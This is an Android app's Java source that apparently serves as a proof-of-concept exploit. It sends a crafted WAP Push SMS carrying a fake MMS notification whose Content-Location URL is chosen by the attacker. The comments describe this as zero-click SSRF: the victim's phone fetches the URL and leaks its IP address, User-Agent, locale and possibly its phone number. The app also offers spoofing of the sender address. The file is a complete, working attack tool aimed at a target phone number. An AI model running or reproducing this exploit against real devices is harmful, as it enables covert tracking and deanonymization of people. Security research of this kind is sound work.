package com.markb.wappushcrash;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.Editable;
import android.text.InputType;
import android.text.TextWatcher;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.AdapterView;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Spinner;
import android.widget.TextView;
import android.widget.Toast;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/**
 * MMS Notification Injection via WAP Push.
 *
 * Sends a crafted WAP Push PDU with content-type application/vnd.wap.mms-message
 * (0x3E) on port 2948. The body is a valid MMS m-notification-ind PDU whose
 * Content-Location field points to an arbitrary URL.
 *
 * On the receiving device, InboundSmsHandler routes the PDU through
 * WapPushOverSms → PushReceiver → NotificationTransaction. If auto-download
 * is enabled and the MMS APN is internet-routable, the device makes an HTTP GET
 * to the Content-Location URL — disclosing the victim's IP, User-Agent, locale,
 * and potentially their phone number (carrier config LINE1 macro).
 *
 * No URL validation exists at any layer of the AOSP MMS notification path.
 */
public class MainActivity3 extends Activity {

    private static final String ACTION_SENT = "com.markb.wappushcrash.MMS_NOTIF_SENT";
    private static final short WAP_PORT = 2948;
    private static final int MAX_PAYLOAD = 133;

    // MMS PDU header field tokens (assigned_number | 0x80)
    private static final byte HDR_MESSAGE_TYPE     = (byte) 0x8C;
    private static final byte HDR_TRANSACTION_ID   = (byte) 0x98;
    private static final byte HDR_MMS_VERSION      = (byte) 0x8D;
    private static final byte HDR_FROM             = (byte) 0x89;
    private static final byte HDR_MESSAGE_CLASS    = (byte) 0x8A;
    private static final byte HDR_MESSAGE_SIZE     = (byte) 0x8E;
    private static final byte HDR_EXPIRY           = (byte) 0x88;
    private static final byte HDR_CONTENT_LOCATION = (byte) 0x83;
    private static final byte HDR_SUBJECT          = (byte) 0x96;

    // Message type: m-notification-ind
    private static final byte MSG_TYPE_NOTIFICATION_IND = (byte) 0x82;

    // From field tokens
    private static final byte FROM_INSERT_ADDRESS  = (byte) 0x81;
    private static final byte FROM_ADDRESS_PRESENT = (byte) 0x80;

    // Expiry token
    private static final byte EXPIRY_RELATIVE = (byte) 0x81;

    // MMS version values
    private static final String[] VERSION_LABELS = {"1.0", "1.1", "1.2", "1.3"};
    private static final byte[] VERSION_BYTES =
            {(byte) 0x90, (byte) 0x91, (byte) 0x92, (byte) 0x93};

    // Message class values
    private static final String[] CLASS_LABELS =
            {"Personal", "Advertisement", "Informational", "Auto"};
    private static final byte[] CLASS_BYTES =
            {(byte) 0x80, (byte) 0x81, (byte) 0x82, (byte) 0x83};

    private EditText phoneInput, urlInput, txnIdInput, fromInput;
    private EditText subjectInput, msgSizeInput, expiryInput;
    private Spinner simSpinner, classSpinner, versionSpinner;
    private CheckBox cbFrom, cbSubject;
    private TextView sizeText, hexText, statusText;
    private List<SubscriptionInfo> subs = new ArrayList<>();
    private BroadcastReceiver sentRx;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().getDecorView().setBackgroundColor(0xFF1B1B2F);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(40, 80, 40, 60);

        addText(root, "MMS Notification Injection", 22,
                Typeface.BOLD, 0xFFEEEEEE, 0, 0, 0, 2);
        addText(root, "Fake m-notification-ind via WAP Push — zero-click SSRF",
                12, 0, 0xFF777799, 0, 0, 0, 20);

        // ── Recipient ──
        section(root, "TARGET");
        phoneInput = field(root, "Phone number", "+61412345678",
                InputType.TYPE_CLASS_PHONE);
        label(root, "Send from SIM");
        simSpinner = new Spinner(this);
        root.addView(simSpinner);

        // ── MMS Notification ──
        section(root, "MMS NOTIFICATION");
        urlInput = field(root, "Content-Location (attacker URL)", null,
                InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_URI);
        urlInput.setText("http://example.com/mms");

        txnIdInput = field(root, "Transaction ID", null,
                InputType.TYPE_CLASS_TEXT);
        txnIdInput.setText("txn" + (System.currentTimeMillis() % 100000));

        // From address (optional)
        LinearLayout fromRow = new LinearLayout(this);
        fromRow.setOrientation(LinearLayout.HORIZONTAL);
        fromRow.setGravity(Gravity.CENTER_VERTICAL);
        fromRow.setPadding(0, 12, 0, 0);
        cbFrom = new CheckBox(this);
        cbFrom.setText("Spoof From address: ");
        cbFrom.setTextColor(0xFFCCCCCC);
        fromRow.addView(cbFrom);
        root.addView(fromRow);

        fromInput = new EditText(this);
        fromInput.setSingleLine(true);
        fromInput.setInputType(InputType.TYPE_CLASS_PHONE);
        fromInput.setHint("+1234567890");
        fromInput.setEnabled(false);
        fromInput.setTextColor(0xFFEEEEEE);
        fromInput.setHintTextColor(0xFF555566);
        fromInput.setBackgroundColor(0xFF2A2A3D);
        fromInput.setPadding(16, 14, 16, 14);
        root.addView(fromInput);
        cbFrom.setOnCheckedChangeListener((b, c) -> {
            fromInput.setEnabled(c);
            preview();
        });

        // Subject (optional)
        LinearLayout subjRow = new LinearLayout(this);
        subjRow.setOrientation(LinearLayout.HORIZONTAL);
        subjRow.setGravity(Gravity.CENTER_VERTICAL);
        subjRow.setPadding(0, 12, 0, 0);
        cbSubject = new CheckBox(this);
        cbSubject.setText("Include Subject");
        cbSubject.setTextColor(0xFFCCCCCC);
        subjRow.addView(cbSubject);
        root.addView(subjRow);

        subjectInput = new EditText(this);
        subjectInput.setSingleLine(true);
        subjectInput.setInputType(InputType.TYPE_CLASS_TEXT);
        subjectInput.setHint("MMS subject line");
        subjectInput.setEnabled(false);
        subjectInput.setTextColor(0xFFEEEEEE);
        subjectInput.setHintTextColor(0xFF555566);
        subjectInput.setBackgroundColor(0xFF2A2A3D);
        subjectInput.setPadding(16, 14, 16, 14);
        root.addView(subjectInput);
        cbSubject.setOnCheckedChangeListener((b, c) -> {
            subjectInput.setEnabled(c);
            preview();
        });

        // ── Parameters ──
        section(root, "MMS PARAMETERS");

        label(root, "MMS version");
        versionSpinner = new Spinner(this);
        ArrayAdapter<String> va = new ArrayAdapter<>(this,
                android.R.layout.simple_spinner_item, VERSION_LABELS);
        va.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        versionSpinner.setAdapter(va);
        versionSpinner.setSelection(2); // 1.2 default
        root.addView(versionSpinner);

        label(root, "Message class");
        classSpinner = new Spinner(this);
        ArrayAdapter<String> ca = new ArrayAdapter<>(this,
                android.R.layout.simple_spinner_item, CLASS_LABELS);
        ca.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        classSpinner.setAdapter(ca);
        classSpinner.setSelection(0); // Personal default
        root.addView(classSpinner);

        msgSizeInput = field(root, "Message size (bytes, fake)",
                null, InputType.TYPE_CLASS_NUMBER);
        msgSizeInput.setText("4096");

        expiryInput = field(root, "Expiry (seconds from now)",
                null, InputType.TYPE_CLASS_NUMBER);
        expiryInput.setText("86400");

        // ── Payload ──
        section(root, "PAYLOAD PREVIEW");
        sizeText = new TextView(this);
        sizeText.setTextSize(13);
        root.addView(sizeText);
        hexText = new TextView(this);
        hexText.setTypeface(Typeface.MONOSPACE);
        hexText.setTextSize(10);
        hexText.setTextColor(0xFF80FF80);
        hexText.setBackgroundColor(0xFF0D0D1A);
        hexText.setPadding(16, 12, 16, 12);
        hexText.setTextIsSelectable(true);
        root.addView(hexText);

        // ── Annotation ──
        addText(root,
                "WSP: 01 06 01 BE → Push PDU, content-type=MMS\n"
                + "Body: OMA-MMS m-notification-ind encoding\n"
                + "Content-Location = URL victim device fetches",
                10, 0, 0xFF556677, 0, 12, 0, 0);

        // ── Send ──
        Button sendBtn = new Button(this);
        sendBtn.setText("SEND MMS NOTIFICATION");
        sendBtn.setTextColor(Color.WHITE);
        sendBtn.setBackgroundColor(0xFFCC3333);
        sendBtn.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams bp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        bp.setMargins(0, 28, 0, 0);
        sendBtn.setLayoutParams(bp);
        sendBtn.setOnClickListener(v -> doSend());
        root.addView(sendBtn);

        statusText = new TextView(this);
        statusText.setTextIsSelectable(true);
        statusText.setTextColor(0xFFB0B0CC);
        statusText.setPadding(0, 20, 0, 0);
        root.addView(statusText);

        addText(root,
                "Effect: victim's MMS app receives a fake MMS notification. "
                + "If auto-download is on and MMS APN is internet-routable, "
                + "the device makes HTTP GET to the Content-Location URL — "
                + "leaking IP, User-Agent, locale, and possibly phone number.",
                11, 0, 0xFF555566, 0, 32, 0, 0);

        ScrollView sv = new ScrollView(this);
        sv.addView(root, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT));
        setContentView(sv);

        // Live preview listeners
        TextWatcher tw = new SimpleWatcher(this::preview);
        urlInput.addTextChangedListener(tw);
        txnIdInput.addTextChangedListener(tw);
        fromInput.addTextChangedListener(tw);
        subjectInput.addTextChangedListener(tw);
        msgSizeInput.addTextChangedListener(tw);
        expiryInput.addTextChangedListener(tw);
        versionSpinner.setOnItemSelectedListener(new SimpleSelect(this::preview));
        classSpinner.setOnItemSelectedListener(new SimpleSelect(this::preview));

        requestPerms();
        loadSims();
        registerSentRx();
        preview();
    }

    // ── UI helpers ─────────────────────────────────────────

    private void section(LinearLayout p, String t) {
        TextView tv = new TextView(this);
        tv.setText(t);
        tv.setTextSize(11);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setTextColor(0xFFBB5555);
        tv.setPadding(0, 32, 0, 8);
        p.addView(tv);
    }

    private void label(LinearLayout p, String t) {
        TextView tv = new TextView(this);
        tv.setText(t);
        tv.setTextColor(0xFFAAAAAA);
        tv.setTextSize(13);
        tv.setPadding(0, 12, 0, 4);
        p.addView(tv);
    }

    private EditText field(LinearLayout p, String lbl, String hint, int type) {
        label(p, lbl);
        EditText e = new EditText(this);
        e.setSingleLine(true);
        e.setInputType(type);
        if (hint != null) e.setHint(hint);
        e.setTextColor(0xFFEEEEEE);
        e.setHintTextColor(0xFF555566);
        e.setBackgroundColor(0xFF2A2A3D);
        e.setPadding(16, 14, 16, 14);
        p.addView(e);
        return e;
    }

    private void addText(ViewGroup p, String t, float size, int style,
                         int color, int pl, int pt, int pr, int pb) {
        TextView tv = new TextView(this);
        tv.setText(t);
        tv.setTextSize(size);
        if (style != 0) tv.setTypeface(null, style);
        tv.setTextColor(color);
        tv.setPadding(pl, pt, pr, pb);
        p.addView(tv);
    }

    // ── MMS PDU encoding ──────────────────────────────────

    /**
     * Build a complete WSP Push + MMS m-notification-ind payload.
     *
     * WSP:  01 06 01 BE
     *   01 = transaction id, 06 = push PDU, 01 = header len, BE = MMS content-type
     *
     * MMS body fields (OMA-TS-MMS_ENC):
     *   8C 82           — Message-Type: m-notification-ind
     *   98 txnid\0      — Transaction-Id
     *   8D VV           — MMS-Version
     *   89 VL [80 addr\0 | 81] — From
     *   8A CC           — Message-Class
     *   8E LL BB..      — Message-Size (long-integer)
     *   88 VL 81 LL BB  — Expiry (relative, long-integer)
     *   83 url\0        — Content-Location
     *   96 subject\0    — Subject (optional)
     */
    private byte[] buildPayload() {
        ByteArrayOutputStream o = new ByteArrayOutputStream();

        // ── WSP Push header ──
        o.write(0x01);  // Transaction ID
        o.write(0x06);  // PDU type: Push
        o.write(0x01);  // Header length: 1 (content-type only)
        o.write(0xBE);  // Content-Type: application/vnd.wap.mms-message

        // ── MMS notification body ──

        // X-Mms-Message-Type: m-notification-ind
        o.write(HDR_MESSAGE_TYPE & 0xFF);
        o.write(MSG_TYPE_NOTIFICATION_IND & 0xFF);

        // X-Mms-Transaction-Id
        String txnId = txnIdInput.getText().toString().trim();
        if (txnId.isEmpty()) txnId = "txn" + System.currentTimeMillis();
        o.write(HDR_TRANSACTION_ID & 0xFF);
        writeTextString(o, txnId);

        // X-Mms-MMS-Version
        int verPos = versionSpinner.getSelectedItemPosition();
        if (verPos < 0) verPos = 0;
        o.write(HDR_MMS_VERSION & 0xFF);
        o.write(VERSION_BYTES[verPos] & 0xFF);

        // X-Mms-From
        o.write(HDR_FROM & 0xFF);
        if (cbFrom.isChecked()) {
            String from = fromInput.getText().toString().trim();
            if (!from.isEmpty()) {
                String addr = from + "/TYPE=PLMN";
                byte[] addrBytes = addr.getBytes(StandardCharsets.UTF_8);
                // value-length = 1 (address-present) + addrBytes + 1 (null)
                o.write(1 + addrBytes.length + 1);
                o.write(FROM_ADDRESS_PRESENT & 0xFF);
                o.write(addrBytes, 0, addrBytes.length);
                o.write(0x00);
            } else {
                o.write(0x01);
                o.write(FROM_INSERT_ADDRESS & 0xFF);
            }
        } else {
            o.write(0x01);
            o.write(FROM_INSERT_ADDRESS & 0xFF);
        }

        // X-Mms-Message-Class
        int clsPos = classSpinner.getSelectedItemPosition();
        if (clsPos < 0) clsPos = 0;
        o.write(HDR_MESSAGE_CLASS & 0xFF);
        o.write(CLASS_BYTES[clsPos] & 0xFF);

        // X-Mms-Message-Size
        long msgSize;
        try {
            msgSize = Long.parseLong(msgSizeInput.getText().toString().trim());
        } catch (NumberFormatException e) {
            msgSize = 4096;
        }
        o.write(HDR_MESSAGE_SIZE & 0xFF);
        writeLongInteger(o, msgSize);

        // X-Mms-Expiry (relative)
        long expirySec;
        try {
            expirySec = Long.parseLong(expiryInput.getText().toString().trim());
        } catch (NumberFormatException e) {
            expirySec = 86400;
        }
        o.write(HDR_EXPIRY & 0xFF);
        byte[] expiryVal = longIntegerBytes(expirySec);
        // value-length = 1 (relative-token) + 1 (short-length) + expiryVal.length
        o.write(1 + 1 + expiryVal.length);
        o.write(EXPIRY_RELATIVE & 0xFF);
        o.write(expiryVal.length);
        o.write(expiryVal, 0, expiryVal.length);

        // X-Mms-Content-Location (the URL the victim fetches)
        String url = urlInput.getText().toString().trim();
        o.write(HDR_CONTENT_LOCATION & 0xFF);
        writeTextString(o, url);

        // X-Mms-Subject (optional)
        if (cbSubject.isChecked()) {
            String subj = subjectInput.getText().toString().trim();
            if (!subj.isEmpty()) {
                o.write(HDR_SUBJECT & 0xFF);
                writeEncodedString(o, subj);
            }
        }

        return o.toByteArray();
    }

    private void writeTextString(ByteArrayOutputStream o, String s) {
        byte[] b = s.getBytes(StandardCharsets.UTF_8);
        o.write(b, 0, b.length);
        o.write(0x00);
    }

    private void writeEncodedString(ByteArrayOutputStream o, String s) {
        byte[] b = s.getBytes(StandardCharsets.UTF_8);
        boolean allAscii = true;
        for (byte v : b) {
            if ((v & 0xFF) > 127) { allAscii = false; break; }
        }
        if (allAscii) {
            writeTextString(o, s);
        } else {
            // value-length + charset(UTF-8=0x6A as short-integer 0xEA) + text\0
            int valLen = 1 + b.length + 1;
            o.write(valLen);
            o.write(0xEA); // UTF-8 charset as short-integer (0x6A | 0x80)
            o.write(b, 0, b.length);
            o.write(0x00);
        }
    }

    private void writeLongInteger(ByteArrayOutputStream o, long val) {
        byte[] b = longIntegerBytes(val);
        o.write(b.length); // short-length
        o.write(b, 0, b.length);
    }

    private byte[] longIntegerBytes(long val) {
        if (val == 0) return new byte[]{0};
        int len = 0;
        long tmp = val;
        while (tmp > 0) { len++; tmp >>= 8; }
        byte[] b = new byte[len];
        for (int i = len - 1; i >= 0; i--) {
            b[i] = (byte) (val & 0xFF);
            val >>= 8;
        }
        return b;
    }

    // ── Payload preview ───────────────────────────────────

    private byte[] currentPayload() {
        String url = urlInput.getText().toString().trim();
        if (url.isEmpty()) return null;
        try {
            return buildPayload();
        } catch (Exception e) {
            return null;
        }
    }

    private void preview() {
        try {
            byte[] p = currentPayload();
            if (p == null) {
                sizeText.setText("Enter Content-Location URL to see preview");
                sizeText.setTextColor(0xFFAAAA77);
                hexText.setText("");
                return;
            }
            boolean ok = p.length <= MAX_PAYLOAD;
            sizeText.setText(p.length + " / " + MAX_PAYLOAD + " bytes"
                    + (ok ? " OK" : " TOO LARGE"));
            sizeText.setTextColor(ok ? 0xFF80FF80 : 0xFFFF6060);

            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < p.length; i++) {
                if (i > 0 && i % 16 == 0) sb.append('\n');
                else if (i > 0 && i % 8 == 0) sb.append("  ");
                else if (i > 0) sb.append(' ');
                sb.append(String.format("%02X", p[i] & 0xFF));
            }
            hexText.setText(sb.toString());
        } catch (Exception e) {
            sizeText.setText("Encoding error");
            sizeText.setTextColor(0xFFFF6060);
            hexText.setText(e.getMessage());
        }
    }

    // ── Send ──────────────────────────────────────────────

    private void doSend() {
        String dest = phoneInput.getText().toString().trim();
        if (dest.isEmpty()) {
            statusText.setText("Enter phone number.");
            return;
        }

        byte[] payload = currentPayload();
        if (payload == null) {
            statusText.setText("Enter Content-Location URL.");
            return;
        }

        String url = urlInput.getText().toString().trim();
        if (!url.startsWith("http://") && !url.startsWith("https://")) {
            statusText.setText("URL must start with http:// or https://");
            return;
        }

        if (payload.length > MAX_PAYLOAD) {
            statusText.setText("Payload " + payload.length + "B exceeds "
                    + MAX_PAYLOAD + "B limit. Shorten URL or disable optional fields.");
            return;
        }

        if (checkSelfPermission(Manifest.permission.SEND_SMS)
                != PackageManager.PERMISSION_GRANTED) {
            statusText.setText("SEND_SMS not granted.");
            return;
        }

        try {
            SmsManager mgr;
            int sel = simSpinner.getSelectedItemPosition();
            int subId = -1;
            if (!subs.isEmpty()) {
                if (sel < 0 || sel >= subs.size()) sel = 0;
                subId = subs.get(sel).getSubscriptionId();
                mgr = getSystemService(SmsManager.class)
                        .createForSubscriptionId(subId);
            } else {
                mgr = getSystemService(SmsManager.class);
            }

            PendingIntent pi = PendingIntent.getBroadcast(this,
                    (int) System.currentTimeMillis(),
                    new Intent(ACTION_SENT),
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

            mgr.sendDataMessage(dest, null, WAP_PORT, payload, pi, null);

            String ts = new SimpleDateFormat("HH:mm:ss", Locale.US)
                    .format(new Date());

            statusText.setText("[" + ts + "] Submitted\n"
                    + "To: " + dest + "\n"
                    + (subId != -1 ? "SIM: subId " + subId + "\n" : "")
                    + "Port: " + WAP_PORT + " | " + payload.length + " bytes\n"
                    + "Content-Location: " + url + "\n"
                    + "Transaction-Id: "
                    + txnIdInput.getText().toString().trim() + "\n\n"
                    + "Waiting for sent callback...");

            Toast.makeText(this, "MMS notification submitted",
                    Toast.LENGTH_SHORT).show();

        } catch (SecurityException e) {
            statusText.setText("Security error: " + e.getMessage());
        } catch (Exception e) {
            statusText.setText("Error: " + e.getMessage());
        }
    }

    // ── Broadcast receiver ────────────────────────────────

    private void registerSentRx() {
        sentRx = new BroadcastReceiver() {
            @Override
            public void onReceive(Context ctx, Intent intent) {
                String ts = new SimpleDateFormat("HH:mm:ss", Locale.US)
                        .format(new Date());
                String msg;
                switch (getResultCode()) {
                    case RESULT_OK:
                        msg = "Sent OK"; break;
                    case SmsManager.RESULT_ERROR_GENERIC_FAILURE:
                        msg = "Generic failure"; break;
                    case SmsManager.RESULT_ERROR_NO_SERVICE:
                        msg = "No service"; break;
                    case SmsManager.RESULT_ERROR_RADIO_OFF:
                        msg = "Radio off"; break;
                    case SmsManager.RESULT_ERROR_NULL_PDU:
                        msg = "Null PDU"; break;
                    default:
                        msg = "Code " + getResultCode(); break;
                }
                String cur = statusText.getText().toString();
                statusText.setText(cur.replace(
                        "Waiting for sent callback...",
                        "[" + ts + "] " + msg));
            }
        };
        IntentFilter f = new IntentFilter(ACTION_SENT);
        if (Build.VERSION.SDK_INT >= 33) {
            registerReceiver(sentRx, f, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(sentRx, f);
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (sentRx != null) {
            try { unregisterReceiver(sentRx); } catch (Exception ignored) {}
        }
    }

    // ── Permissions & SIM ─────────────────────────────────

    private void requestPerms() {
        List<String> need = new ArrayList<>();
        for (String p : new String[]{
                Manifest.permission.SEND_SMS,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_PHONE_NUMBERS}) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                need.add(p);
        }
        if (!need.isEmpty())
            requestPermissions(need.toArray(new String[0]), 10);
    }

    @Override
    public void onRequestPermissionsResult(
            int req, String[] perms, int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        if (req == 10) loadSims();
    }

    private void loadSims() {
        if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE)
                != PackageManager.PERMISSION_GRANTED) return;
        try {
            SubscriptionManager sm = (SubscriptionManager)
                    getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            List<SubscriptionInfo> active =
                    sm == null ? null : sm.getActiveSubscriptionInfoList();
            subs.clear();
            if (active != null) subs.addAll(active);

            List<String> labels = new ArrayList<>();
            for (SubscriptionInfo s : subs)
                labels.add(s.getDisplayName() + " (slot " + s.getSimSlotIndex()
                        + ", sub " + s.getSubscriptionId() + ")");
            if (labels.isEmpty()) labels.add("Default SIM");

            ArrayAdapter<String> ad = new ArrayAdapter<>(this,
                    android.R.layout.simple_spinner_item, labels);
            ad.setDropDownViewResource(
                    android.R.layout.simple_spinner_dropdown_item);
            simSpinner.setAdapter(ad);
            simSpinner.setOnItemSelectedListener(
                    new SimpleSelect(this::autofillPhone));
            autofillPhone();
        } catch (Exception e) {
            statusText.setText("SIM error: " + e.getMessage());
        }
    }

    private void autofillPhone() {
        if (subs.size() < 2) return;
        int sender = simSpinner.getSelectedItemPosition();
        if (sender < 0) sender = 0;
        SubscriptionManager sm = (SubscriptionManager)
                getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
        for (int i = 0; i < subs.size(); i++) {
            if (i == sender) continue;
            String n = resolveNum(sm, subs.get(i));
            if (n != null && !n.isEmpty()) {
                phoneInput.setText(n);
                return;
            }
        }
    }

    private String resolveNum(SubscriptionManager sm, SubscriptionInfo s) {
        int id = s.getSubscriptionId();
        try {
            String n = sm.getPhoneNumber(id);
            if (n != null && !n.isEmpty()) return n;
        } catch (Exception ignored) {}
        for (int src : new int[]{
                SubscriptionManager.PHONE_NUMBER_SOURCE_IMS,
                SubscriptionManager.PHONE_NUMBER_SOURCE_CARRIER,
                SubscriptionManager.PHONE_NUMBER_SOURCE_UICC}) {
            try {
                String n = sm.getPhoneNumber(id, src);
                if (n != null && !n.isEmpty()) return n;
            } catch (Exception ignored) {}
        }
        String n = s.getNumber();
        return (n != null && !n.isEmpty()) ? n : null;
    }

    // ── Listener helpers ──────────────────────────────────

    private static final class SimpleWatcher implements TextWatcher {
        private final Runnable action;
        SimpleWatcher(Runnable action) { this.action = action; }
        @Override public void beforeTextChanged(CharSequence s, int a, int b, int c) {}
        @Override public void onTextChanged(CharSequence s, int a, int b, int c) {}
        @Override public void afterTextChanged(Editable e) { action.run(); }
    }

    private static final class SimpleSelect implements AdapterView.OnItemSelectedListener {
        private final Runnable action;
        SimpleSelect(Runnable action) { this.action = action; }
        @Override public void onItemSelected(AdapterView<?> p, View v, int pos, long id) {
            action.run();
        }
        @Override public void onNothingSelected(AdapterView<?> p) {}
    }
}
